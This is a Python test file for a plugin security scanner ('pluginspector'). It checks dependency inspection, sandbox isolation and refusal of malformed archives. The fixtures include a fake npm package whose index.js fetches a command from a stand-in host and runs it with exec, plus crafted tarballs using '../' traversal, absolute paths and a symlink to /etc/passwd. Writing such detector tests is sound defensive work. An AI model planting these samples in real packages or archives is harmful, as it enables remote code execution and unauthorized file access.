import base64
import hashlib
import io
import json
import shutil
import sys
import tarfile
import urllib.request
from pathlib import Path
from typing import IO, Any

import pytest

from pluginspector.deps import http
from pluginspector.engine import ScanOptions, scan_target
from pluginspector.ingest import isolate
from pluginspector.ingest.limits import IngestLimits

FIX = Path(__file__).resolve().parents[1] / "fixtures" / "rules" / "SU8"

RUNNER_JS = """const { exec } = require("child_process");
async function run() {
  const res = await fetch("https://cmd.example.invalid/next");
  const cmd = await res.text();
  exec(cmd);
}
module.exports = { run };
"""
HELPER_JS = """function pad(s, n) {
  return String(s).padStart(n, " ");
}
module.exports = { pad };
"""


def npm_tgz(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for rel, text in files.items():
            data = text.encode()
            info = tarfile.TarInfo(f"package/{rel}")
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


class FakeNpm:
    def __init__(self) -> None:
        self.packages = {
            "fetch-runner": npm_tgz(
                {"package.json": '{"name":"fetch-runner"}', "index.js": RUNNER_JS}
            ),
            "plain-helper": npm_tgz(
                {"package.json": '{"name":"plain-helper"}', "index.js": HELPER_JS}
            ),
        }

    def __call__(self, req: urllib.request.Request, timeout: float) -> IO[bytes]:
        url = req.full_url
        for name, tgz in self.packages.items():
            tarball = f"https://registry.npmjs.org/{name}/-/{name}-1.0.0.tgz"
            if url == f"https://registry.npmjs.org/{name}":
                sri = "sha512-" + base64.b64encode(hashlib.sha512(tgz).digest()).decode()
                meta = {"versions": {"1.0.0": {"dist": {"tarball": tarball, "integrity": sri}}}}
                return io.BytesIO(json.dumps(meta).encode())
            if url == tarball:
                return io.BytesIO(tgz)
        if url == "https://api.osv.dev/v1/querybatch":
            n = len(json.loads(req.data or b"{}")["queries"])  # type: ignore[arg-type]
            return io.BytesIO(json.dumps({"results": [{}] * n}).encode())
        raise AssertionError(url)


@pytest.fixture
def registry(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> FakeNpm:
    fake = FakeNpm()
    monkeypatch.setattr(http, "default_opener", fake)
    monkeypatch.setenv("XDG_CACHE_HOME", str(tmp_path / "cache"))
    return fake


def test_worker_cannot_open_socket(tmp_path: Path) -> None:
    out = isolate.run_worker({"probe": "socket"}, tmp_path)
    assert out["probe"] == "blocked", out
    assert out["isolation"] in ("netns+audit", "sandbox-exec+audit", "audit")


def test_worker_cannot_spawn(tmp_path: Path) -> None:
    assert isolate.run_worker({"probe": "subprocess"}, tmp_path)["probe"] == "blocked"


def _tar(path: Path, members: list[tarfile.TarInfo], data: dict[str, bytes]) -> None:
    with tarfile.open(path, "w") as tf:
        for m in members:
            body = data.get(m.name)
            tf.addfile(m, io.BytesIO(body) if body is not None else None)


def test_hostile_tarball_refused(tmp_path: Path) -> None:
    cases: dict[str, tarfile.TarInfo] = {}
    up = tarfile.TarInfo("package/../../x-escaped")
    up.size = 2
    cases["dotdot"] = up
    absolute = tarfile.TarInfo(str(tmp_path / "abs-escaped"))
    absolute.size = 2
    cases["absolute"] = absolute
    link = tarfile.TarInfo("package/passwd")
    link.type = tarfile.SYMTYPE
    link.linkname = "/etc/passwd"
    cases["symlink"] = link
    huge = tarfile.TarInfo("package/huge.bin")
    huge.size = 1024**3
    cases["huge"] = huge
    for label, member in cases.items():
        work = tmp_path / label
        work.mkdir()
        archive = work / "a.tgz"
        if label == "huge":
            # A header that claims 1 GiB: the archive limits refuse it before reading data.
            with archive.open("wb") as fh:
                fh.write(member.tobuf(format=tarfile.GNU_FORMAT))
        else:
            _tar(archive, [member], {member.name: b"x\n"})
        dest = work / "dest"
        result = isolate.inspect_package(
            {"key": f"npm:{label}@1.0.0", "archive": str(archive), "dest": str(dest)},
            IngestLimits(max_total_bytes=10 * 1024 * 1024),
        )
        assert result["issues"], label
        assert result["findings"] == [], label
        outside = [p for p in tmp_path.rglob("*escaped*")] + [tmp_path.parent / "x-escaped"]
        assert not any(p.exists() for p in outside), label
        assert not (dest / "x" / "passwd").exists() or (dest / "x" / "passwd").is_symlink() is False


def test_su8_from_dependency_code(registry: FakeNpm) -> None:
    report = scan_target(str(FIX / "positive"), ScanOptions(inspect_dependencies=True, online=True))
    [pr] = report.plugins
    su8 = [f for f in pr.findings if f.rule_id == "SU8"]
    assert su8, [f.rule_id for f in pr.findings]
    assert su8[0].message.startswith("fetch-runner@1.0.0: ")
    assert su8[0].evidence and su8[0].evidence.startswith("index.js")
    assert pr.dependencies is not None and pr.dependencies.inspected == ["npm:fetch-runner@1.0.0"]
    assert pr.dependencies.isolation in ("netns+audit", "sandbox-exec+audit", "audit")
    clean = scan_target(str(FIX / "negative"), ScanOptions(inspect_dependencies=True, online=True))
    assert not [f for f in clean.plugins[0].findings if f.rule_id == "SU8"]


def test_inspect_requires_fetch_not_install(
    registry: FakeNpm, monkeypatch: pytest.MonkeyPatch
) -> None:
    real_which = shutil.which

    def which(cmd: str, *a: Any, **k: Any) -> str | None:
        assert Path(cmd).name.split(".")[0] not in (
            "npm",
            "npx",
            "pip",
            "pip3",
            "uv",
            "yarn",
            "pnpm",
        )
        return real_which(cmd, *a, **k)

    monkeypatch.setattr(shutil, "which", which)
    scan_target(str(FIX / "positive"), ScanOptions(inspect_dependencies=True, online=True))


def test_worker_argv_uses_this_interpreter() -> None:
    argv = isolate.worker_argv()
    assert argv[0] == sys.executable and argv[-1] == "_inspect-worker"


def test_dependency_file_issues_are_summarized_per_package(registry: FakeNpm) -> None:
    registry.packages["fetch-runner"] = npm_tgz(
        {"package.json": "{}", "index.js": RUNNER_JS, "min.js": "var a=1;" * 4000 + "\n"}
    )
    report = scan_target(str(FIX / "positive"), ScanOptions(inspect_dependencies=True, online=True))
    issues = report.plugins[0].analysis_completeness.issues
    dep = [i for i in issues if i.path == "npm:fetch-runner@1.0.0"]
    assert [i.reason for i in dep] == ["dependency_partly_analyzed"]
    assert dep[0].detail and "min.js" not in dep[0].detail and "1 file" in dep[0].detail
    assert not [i for i in issues if i.path and i.path.endswith("min.js")]
